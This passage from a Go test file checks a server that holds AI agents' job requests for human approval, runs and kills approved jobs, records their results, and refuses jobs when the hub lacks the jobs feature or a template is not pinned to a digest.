	published["FeaturesOff"] = []string{"jobs"}
	data, _ = json.Marshal(published)
	if err := os.WriteFile(filepath.Join(r.srv.dir, "templates.json"), data, 0o644); err != nil {
		t.Fatal(err)
	}
	if _, refused := r.runJob("coder", deploy(nil)); !strings.Contains(refused, "turned the jobs feature off") {
		t.Errorf("with the feature off: %q", refused)
	}

	// The hub lacks it: the link says what is in use.
	other := jobbing(t)
	response := other.asOperator("PUT", "/v1/features", `{"features":["core","messages"]}`)
	response.Body.Close()
	if response.StatusCode != http.StatusNoContent {
		t.Fatalf("put features: %d", response.StatusCode)
	}
	if _, refused := other.runJob("coder", deploy(nil)); !strings.Contains(refused, "the hub does not have the jobs feature") {
		t.Errorf("with a hub that lacks it: %q", refused)
	}
	// The link says the hub has the jobs feature: the request is taken.
	response = other.asOperator("PUT", "/v1/features", `{"features":["core","messages","jobs"]}`)
	response.Body.Close()
	if _, refused := other.runJob("coder", deploy(nil)); refused != "" {
		t.Errorf("with a hub that has it: %q", refused)
	}
}

func TestTheJobRecordsAreCappedEvenWhenTheyAreAllApproved(t *testing.T) {
	r := jobbing(t)
	r.srv.jobs.mu.Lock()
	for i := 0; i < maxJobs+20; i++ {
		id := names.NewULID()
		r.srv.jobs.records[id] = &jobRecord{ID: id, Agent: "coder", JobEvent: hublink.JobEvent{State: hublink.JobApproved}}
		r.srv.jobs.order = append(r.srv.jobs.order, id)
	}
	r.srv.trimJobs()
	kept := len(r.srv.jobs.records)
	r.srv.jobs.mu.Unlock()
	if kept != maxJobs {
		t.Errorf("kept %d records, want %d", kept, maxJobs)
	}
}

func TestTheHubLinkMustReportItsFeaturesBeforeARequest(t *testing.T) {
	r := jobbingRaw(t)
	_, refused := r.runJob("coder", deploy(nil))
	if !strings.Contains(refused, "the hub link has not reported its features yet; try again shortly") {
		t.Fatalf("with unreported features: %q", refused)
	}
	if jobs := r.srv.listJobs("coder"); len(jobs) != 0 {
		t.Errorf("a request was taken while the features were unknown: %+v", jobs)
	}
}

func TestTheFeaturesControlHeardSurviveARestart(t *testing.T) {
	r := jobbing(t)
	response := r.asOperator("PUT", "/v1/features", `{"features":["core","messages"]}`)
	response.Body.Close()
	if response.StatusCode != http.StatusNoContent {
		t.Fatalf("put features: %d", response.StatusCode)
	}
	reopened, err := newServer(r.srv.dir)
	if err != nil {
		t.Fatal(err)
	}
	features, known := reopened.linkFeatures()
	if !known || !slices.Equal(features, []string{"core", "messages"}) {
		t.Fatalf("features after a restart: %v known=%v", features, known)
	}
	reopened.ops.mu.Lock()
	reopened.ops.follower = 1 // as if a link were following
	reopened.ops.mu.Unlock()
	_, refused := reopened.runJob("coder", jobInput{Template: "prod-deploy", Files: map[string]string{"deploy.sh": "#!/bin/sh\n"},
		Command: []string{"./deploy.sh"}, Secrets: []string{"env/DEPLOY_KEY"}, Services: []string{"db"}})
	if refused == nil || !strings.Contains(refused.Error(), "hub does not have the jobs feature") {
		t.Errorf("after the restart a hub without jobs was not refused: %v", refused)
	}
}

func TestAnApprovalInFlightIsListedAndASameActorRetryReDrivesIt(t *testing.T) {
	r := jobbing(t)
	id, request := pendingRequest(t, r)
	code, body := r.decide("approve", id, request, "user:7", "")
	if code != http.StatusOK {
		t.Fatalf("first approve: %d %s", code, body)
	}
	var first hublink.JobMint
	if err := json.Unmarshal([]byte(body), &first); err != nil {
		t.Fatal(err)
	}
	if first.Committed || first.Job != id || first.Request != request {
		t.Fatalf("first mint: %+v", first)
	}
	listed := r.srv.approvingJobs()
	if len(listed) != 1 || listed[0].Job != id || listed[0].Request != request || listed[0].Actor != "user:7" {
		t.Fatalf("approving jobs: %+v", listed)
	}
	response := r.asOperator("GET", "/v1/jobs/approving", "")
	if response.StatusCode != http.StatusOK {
		t.Fatalf("approving endpoint: %d", response.StatusCode)
	}
	var served []hublink.ApprovingJob
	decode(t, response, &served)
	if len(served) != 1 || served[0].Job != id || served[0].Actor != "user:7" {
		t.Errorf("approving endpoint answered %+v", served)
	}
	// The same person retrying while approving gets the same mint, so the link mints and commits again.
	code, body = r.decide("approve", id, request, "user:7", "")
	if code != http.StatusOK {
		t.Fatalf("retried approve: %d %s", code, body)
	}
	var second hublink.JobMint
	if err := json.Unmarshal([]byte(body), &second); err != nil {
		t.Fatal(err)
	}
	if second.Job != first.Job || second.Template != first.Template || second.Request != first.Request ||
		second.Committed != first.Committed || !slices.Equal(second.Secrets, first.Secrets) || !slices.Equal(second.Services, first.Services) {
		t.Errorf("the retry got a different mint: %+v, want %+v", second, first)
	}
	response = r.asOperator("GET", "/v1/jobs/"+id+"/state", "")
	var state hublink.JobState
	decode(t, response, &state)
	if state.State != hublink.JobApproving || state.Actor != "user:7" {
		t.Errorf("state while approving: %+v", state)
	}
	if code, body := r.decide("approved", id, request, "user:7", ""); code != http.StatusNoContent {
		t.Fatalf("commit: %d %s", code, body)
	}
	// Once the decision stood, a retry says committed and does not re-emit job.approved.
	code, body = r.decide("approve", id, request, "user:7", "")
	if code != http.StatusOK || !strings.Contains(body, `"committed":true`) {
		t.Fatalf("retry after approval: %d %s", code, body)
	}
	approvedEvents := 0
	for _, event := range r.srv.events.all() {
		if event.Type == "job.approved" && event.ID == id {
			approvedEvents++
		}
	}
	if approvedEvents != 1 {
		t.Errorf("job.approved events = %d, want 1", approvedEvents)
	}
}

func TestACommitIsIdempotentPastApprovingForTheSameActor(t *testing.T) {
	r := jobbing(t)
	id, request := pendingRequest(t, r)
	if code, _ := r.decide("approve", id, request, "user:7", ""); code != http.StatusOK {
		t.Fatal("approve")
	}
	if code, _ := r.decide("approved", id, request, "user:7", ""); code != http.StatusNoContent {
		t.Fatal("commit")
	}
	for _, state := range []string{hublink.JobApproved, hublink.JobRunning, hublink.JobDone, hublink.JobKilled} {
		r.srv.jobs.mu.Lock()
		r.srv.jobs.records[id].State = state
		r.srv.jobs.mu.Unlock()
		if code, body := r.decide("approved", id, request, "user:7", ""); code != http.StatusNoContent {
			t.Errorf("commit with the job %s: %d %s", state, code, body)
		}
		if code, body := r.decide("approve", id, request, "user:7", ""); code != http.StatusOK || !strings.Contains(body, `"committed":true`) {
			t.Errorf("approve with the job %s: %d %s", state, code, body)
		}
		if code, _ := r.decide("approved", id, request, "user:8", ""); code != http.StatusConflict {
			t.Errorf("another person's commit with the job %s: %d, want 409", state, code)
		}
	}
}

func TestFinishedRecordsLoadedFromAnOldJobsFileDropTheirBundles(t *testing.T) {
	r := jobbing(t)
	old := map[string]any{"jobs": []map[string]any{
		{"id": "01ARZ3NDEKTSV4RRFFQ69G5FAV", "agent": "coder", "template": "prod-deploy", "state": hublink.JobDenied,
			"files": map[string]string{"deploy.sh": "secret"}, "file_names": []string{"deploy.sh"}, "created": "2026-12-14T00:00:00Z", "updated": "2026-12-14T00:00:00Z"},
		{"id": "01ARZ3NDEKTSV4RRFFQ69G5FAW", "agent": "coder", "template": "prod-deploy", "state": hublink.JobPending,
			"files": map[string]string{"deploy.sh": "keep"}, "file_names": []string{"deploy.sh"}, "created": "2026-12-14T00:00:00Z", "updated": "2026-12-14T00:00:00Z"},
	}}
	data, _ := json.Marshal(old)
	if err := os.WriteFile(r.srv.jobsFile(), data, 0o644); err != nil {
		t.Fatal(err)
	}
	reopened, err := newServer(r.srv.dir)
	if err != nil {
		t.Fatal(err)
	}
	reopened.jobs.mu.Lock()
	finished := reopened.jobs.records["01ARZ3NDEKTSV4RRFFQ69G5FAV"]
	pending := reopened.jobs.records["01ARZ3NDEKTSV4RRFFQ69G5FAW"]
	reopened.jobs.mu.Unlock()
	if finished == nil || finished.Files != nil || !slices.Equal(finished.FileNames, []string{"deploy.sh"}) {
		t.Errorf("the old finished record: %+v", finished)
	}
	if pending == nil || len(pending.Files) != 1 {
		t.Errorf("the pending record lost its bundle: %+v", pending)
	}
}

// approvedJob makes one request and has a person approve it: the state the link runs.
func approvedJob(t *testing.T, r *rig) (string, string) {
	t.Helper()
	id, request := pendingRequest(t, r)
	if code, body := r.decide("approve", id, request, "user:7", ""); code != http.StatusOK {
		t.Fatalf("approve: %d %s", code, body)
	}
	if code, body := r.decide("approved", id, request, "user:7", ""); code != http.StatusNoContent {
		t.Fatalf("commit: %d %s", code, body)
	}
	return id, request
}

func TestAnApprovedJobIsRunThroughItsRecordAndItsEnd(t *testing.T) {
	r := jobbing(t)
	r.register("coder")
	id, request := approvedJob(t, r)

	// The run's record carries the bundle and what the approval covers.
	response := r.asOperator("GET", "/v1/jobs/"+id, "")
	var run hublink.JobRun
	if response.StatusCode != http.StatusOK || json.NewDecoder(response.Body).Decode(&run) != nil {
		t.Fatalf("read the run: %d", response.StatusCode)
	}
	response.Body.Close()
	if run.ID != id || run.Request != request || run.Digest != testDigest || run.Files["deploy.sh"] == "" || run.Runtime != "" ||
		run.Resources != (config.Resources{CPUs: 1.5, Memory: "512m", Pids: 64}) || run.Description != "deploy the release" {
		t.Errorf("run = %+v", run)
	}

	// One link claims it; a second loses, and the hub hears it runs.
	approved := r.asOperator("GET", "/v1/jobs/approved", "")
	var ids []string
	_ = json.NewDecoder(approved.Body).Decode(&ids)
	approved.Body.Close()
	if !slices.Contains(ids, id) {
		t.Errorf("approved jobs = %v, want %s", ids, id)
	}
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/running", ""); response.StatusCode != http.StatusNoContent {
		t.Fatalf("claim: %d", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/running", ""); response.StatusCode != http.StatusConflict {
		t.Errorf("a second claim = %d, want 409", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if event, ok := r.jobEvent("job.running", id); !ok || event.Type != "job.running" {
		t.Errorf("the hub did not hear of the run: %+v", event)
	}
	listedRunning := r.asOperator("GET", "/v1/jobs/running", "")
	if listedRunning.StatusCode != http.StatusOK {
		t.Fatalf("running jobs endpoint: %d", listedRunning.StatusCode)
	}
	var runningIDs []string
	_ = json.NewDecoder(listedRunning.Body).Decode(&runningIDs)
	listedRunning.Body.Close()
	if !slices.Contains(runningIDs, id) {
		t.Errorf("running jobs = %v, want %s", runningIDs, id)
	}

	// Only a hub user kills it, only with the request's hash, and only while it runs.
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/kill", `{"request":"`+request+`","actor":"agent:coder"}`); response.StatusCode != http.StatusBadRequest {
		t.Errorf("an agent killing = %d, want 400", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/kill", `{"request":"`+strings.Repeat("a", 64)+`","actor":"user:7"}`); response.StatusCode != http.StatusConflict {
		t.Errorf("a wrong hash killing = %d, want 409", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/kill", `{"request":"`+request+`","actor":"user:7"}`); response.StatusCode != http.StatusNoContent {
		t.Errorf("kill = %d, want 204", response.StatusCode)
	} else {
		response.Body.Close()
	}

	// The end carries the exit code, the output's hash, and tells the agent; the bundle is dropped, its names kept.
	end := `{"state":"killed","exit":137,"stdout":"secret-ok\n","stderr":"","output":"secret-ok\n","hash":"` + strings.Repeat("b", 64) + `","killed_by":"user:7","reason":"killed"}`
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/done", end); response.StatusCode != http.StatusNoContent {
		t.Fatalf("end: %d", response.StatusCode)
	} else {
		response.Body.Close()
	}
	jobs := r.srv.listJobs("coder")
	if len(jobs) != 1 || jobs[0].State != hublink.JobKilled || jobs[0].Exit != 137 || !slices.Equal(jobs[0].Files, []string{"deploy.sh"}) {
		t.Errorf("jobs = %+v", jobs)
	}
	r.srv.jobs.mu.Lock()
	if record := r.srv.jobs.records[id]; record == nil || record.Files != nil || record.KilledBy != "user:7" {
		t.Errorf("the finished record = %+v", record)
	}
	r.srv.jobs.mu.Unlock()
	event, ok := r.jobEvent("job.killed", id)
	if !ok {
		t.Fatal("no job.killed event")
	}
	var feed hublink.JobEvent
	if err := json.Unmarshal(event.Data, &feed); err != nil {
		t.Fatal(err)
	}
	if feed.Exit != 137 || feed.OutputHash != strings.Repeat("b", 64) || feed.KilledBy != "user:7" ||
		feed.Stdout != "secret-ok\n" || feed.Output != "secret-ok\n" || feed.Description != "deploy the release" {
		t.Errorf("the end's event = %+v", feed)
	}
	// A retried end is not an error; a second end after the record settled is.
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/done", end); response.StatusCode != http.StatusConflict {
		t.Errorf("a second end = %d, want 409", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if response := r.asOperator("GET", "/v1/jobs/"+id, ""); response.StatusCode != http.StatusConflict {
		t.Errorf("reading a finished run = %d, want 409", response.StatusCode)
	} else {
		response.Body.Close()
	}
	if response := r.asOperator("GET", "/v1/jobs/approved", ""); response.StatusCode != http.StatusOK {
		t.Errorf("approved jobs = %d", response.StatusCode)
	} else {
		ids = nil
		_ = json.NewDecoder(response.Body).Decode(&ids)
		response.Body.Close()
		if slices.Contains(ids, id) {
			t.Errorf("a finished job is listed as approved: %v", ids)
		}
	}
}

func TestAJobResultWithTwoFullStreamsReachesTheAgentWithinTheMessageLimit(t *testing.T) {
	r := jobbing(t)
	r.register("coder")
	id, _ := approvedJob(t, r)
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/running", ""); response.StatusCode != http.StatusNoContent {
		t.Fatalf("claim: %d", response.StatusCode)
	} else {
		response.Body.Close()
	}
	end, _ := json.Marshal(map[string]any{
		"state": "done", "exit": 0, "stdout": strings.Repeat("o", 8192), "stderr": strings.Repeat("e", 8192),
		"hash": strings.Repeat("a", 64), "truncated": true,
	})
	response := r.asOperator("POST", "/v1/jobs/"+id+"/done", string(end))
	response.Body.Close()
	if response.StatusCode != http.StatusNoContent {
		t.Fatalf("end: %d", response.StatusCode)
	}
	var told *Message
	for _, m := range r.everFromEgzo("coder") {
		if m.Notice == noticeJob && strings.Contains(m.Text, "Exit code: 0.") {
			m := m
			told = &m
		}
	}
	if told == nil {
		t.Fatal("the agent got no result message for two full streams")
	}
	if len(told.Text) > maxTextSize {
		t.Errorf("the result message is %d bytes, over the %d limit", len(told.Text), maxTextSize)
	}
	for _, want := range []string{"--- stdout ---", "--- stderr ---", "too long", "all output streamed", "oooo", "eeee"} {
		if !strings.Contains(told.Text, want) {
			t.Errorf("the result message lacks %q:\n%s", want, told.Text)
		}
	}
}

func TestClipTextCountsTheEllipsisInTheLimit(t *testing.T) {
	for _, n := range []int{1, 2, 3, 4, 5, 10, 100} {
		got := termsafe.ClipBytes(strings.Repeat("é", 200), n)
		if len(got) > n || !utf8.ValidString(got) {
			t.Errorf("termsafe.ClipBytes(n=%d) = %q (%d bytes)", n, got, len(got))
		}
	}
	if got := termsafe.ClipBytes("abcdef", 4); got != "a…" || len(got) != 4 {
		t.Errorf("termsafe.ClipBytes(abcdef, 4) = %q (%d bytes)", got, len(got))
	}
}

func TestATimeoutKillEventSaysWhoStoppedItAndWhy(t *testing.T) {
	r := jobbing(t)
	r.register("coder")
	id, _ := approvedJob(t, r)
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/running", ""); response.StatusCode != http.StatusNoContent {
		t.Fatalf("claim: %d", response.StatusCode)
	} else {
		response.Body.Close()
	}
	end := `{"state":"killed","exit":-1,"killed_by":"timeout","reason":"it reached the job template's timeout (2s)"}`
	if response := r.asOperator("POST", "/v1/jobs/"+id+"/done", end); response.StatusCode != http.StatusNoContent {
		t.Fatalf("end: %d", response.StatusCode)
	} else {
		response.Body.Close()
	}
	event, ok := r.jobEvent("job.killed", id)
	if !ok {
		t.Fatal("no job.killed event")
	}
	var feed hublink.JobEvent
	if err := json.Unmarshal(event.Data, &feed); err != nil {
		t.Fatal(err)
	}
	if feed.State != hublink.JobKilled || feed.KilledBy != "timeout" || !strings.Contains(feed.Reason, "timeout") {
		t.Errorf("the timeout end's event = %+v", feed)
	}
	r.srv.jobs.mu.Lock()
	record := r.srv.jobs.records[id]
	r.srv.jobs.mu.Unlock()
	if record == nil || record.KilledBy != "timeout" || !strings.Contains(record.Reason, "timeout") {
		t.Errorf("the timeout record = %+v", record)
	}
	told := r.everFromEgzo("coder")
	found := false
	for _, m := range told {
		if m.Notice == noticeJob && strings.Contains(m.Text, "timeout") {
			found = true
		}
	}
	if !found {
		t.Errorf("the agent was not told of the timeout: %+v", told)
	}
}

func TestAnIllegalJobTransitionLeavesTheRecordUntouched(t *testing.T) {
	r := newRig(t)
	record := &jobRecord{ID: "j1", Agent: "coder", JobEvent: hublink.JobEvent{State: hublink.JobPending, Template: "prod-deploy"}}
	edited := false
	if _, err := r.srv.transitionLocked(record, hublink.JobDone, "user:7", "", func(*jobRecord) { edited = true }); err == nil {
		t.Fatal("an illegal transition was accepted")
	}
	if edited || record.State != hublink.JobPending || record.Reason != "" {
		t.Errorf("the illegal transition changed the record: %+v, edit %v", record, edited)
	}
}

// A published job template that still has a build was never pinned by `up`: its image is no digest a person could approve, and
// the request is refused before anything is held.
func TestABuildThatUpDidNotPinIsRefused(t *testing.T) {
	r := jobbing(t)
	path := filepath.Join(r.srv.dir, "templates.json")
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var published map[string]any
	if err := json.Unmarshal(data, &published); err != nil {
		t.Fatal(err)
	}
	published["Jobs"].(map[string]any)["prod-deploy"].(map[string]any)["build"] = map[string]any{"Context": ".", "Dockerfile": "Dockerfile"}
	data, _ = json.Marshal(published)
	if err := os.WriteFile(path, data, 0o644); err != nil {
		t.Fatal(err)
	}
	if _, says := r.runJob("coder", deploy(nil)); !strings.Contains(says, "not pinned to a digest: run `egzo project up`") {
		t.Errorf("a job template with a build = %q, want it refused as not pinned", says)
	}
	if jobs := r.srv.listJobs("coder"); len(jobs) != 0 {
		t.Errorf("jobs = %+v, want none held", jobs)
	}
}
